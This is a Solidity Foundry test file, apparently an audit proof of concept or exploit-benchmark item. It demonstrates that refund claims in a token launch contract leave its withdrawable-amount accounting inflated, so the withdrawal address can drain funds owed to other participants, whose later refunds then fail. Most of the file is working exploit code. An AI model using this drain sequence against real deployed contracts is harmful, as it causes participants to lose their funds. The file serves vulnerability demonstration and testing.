// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_524_L09_r4 is ExhibitHarness {
    address internal v2 = address(7);
    address internal v3 = address(8);
    address internal attacker = user2;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // trusted withdrawal address performs the draining withdrawal
        _setupLaunchGroup();

        _fund(v2);
        _fund(v3);

        _victim(attacker); // attacker is also a participant
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        // Victims + attacker participate while group is ACTIVE
        _participate(user1, "p1", "u1");
        _participate(v2, "p2", "u2");
        _participate(v3, "p3", "u3");
        _participate(attacker, "pa", "ua");

        // Operator finalizes all participations -> withdrawable = 4000e18
        bytes32[] memory winners = new bytes32[](4);
        winners[0] = "p1";
        winners[1] = "p2";
        winners[2] = "p3";
        winners[3] = "pa";
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        // Probe before attack: a fresh victim refund must succeed
        bytes memory data2 = _claimCalldata(v2, "p2", "u2");
        vm.prank(v2);
        (bool okBefore,) = address(launch).call(data2);
        assertTrue(okBefore, "probe before failed");
        _probe("victim_refund", address(launch), data2);

        // ATTACK: attacker claims refund; _processRefund does NOT decrement
        // _withdrawableAmountByCurrency, so withdrawable stays inflated vs balance.
        bytes memory dataA = _claimCalldata(attacker, "pa", "ua");
        vm.prank(attacker);
        (bool okA,) = address(launch).call(dataA);
        assertTrue(okA, "attacker refund failed");

        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        uint256 bal = currency.balanceOf(address(launch));
        // withdrawable (4000e18) now exceeds actual holdings (2000e18)
        assertGt(withdrawable, bal, "no accounting discrepancy");

        // Trusted withdrawal address can now drain the full remaining balance
        // (victims' refundable funds) because withdrawable is overstated.
        vm.prank(testWithdrawalAddress);
        launch.withdraw(address(currency), bal);

        // Probe after attack: a fresh victim refund now reverts (funds drained)
        bytes memory data3 = _claimCalldata(v3, "p3", "u3");
        vm.prank(v3);
        (bool okAfter,) = address(launch).call(data3);
        assertFalse(okAfter, "victim refund still succeeded");
        _probe("victim_refund", address(launch), data3);
    }

    function _fund(address to) private {
        vm.prank(admin.addr);
        currency.transfer(to, 1000 * 10 ** launch.tokenDecimals());
    }

    function _participate(address who, bytes32 partId, bytes32 userId) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: who,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(who);
        currency.approve(address(launch), 1000 * 10 ** launch.tokenDecimals());
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _claimCalldata(address who, bytes32 partId, bytes32 userId) private view returns (bytes memory) {
        ClaimRefundRequest memory req = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: who,
            requestExpiresAt: block.timestamp + 1 hours
        });
        return abi.encodeWithSelector(Launch.claimRefund.selector, req, _signRequest(abi.encode(req)));
    }
}
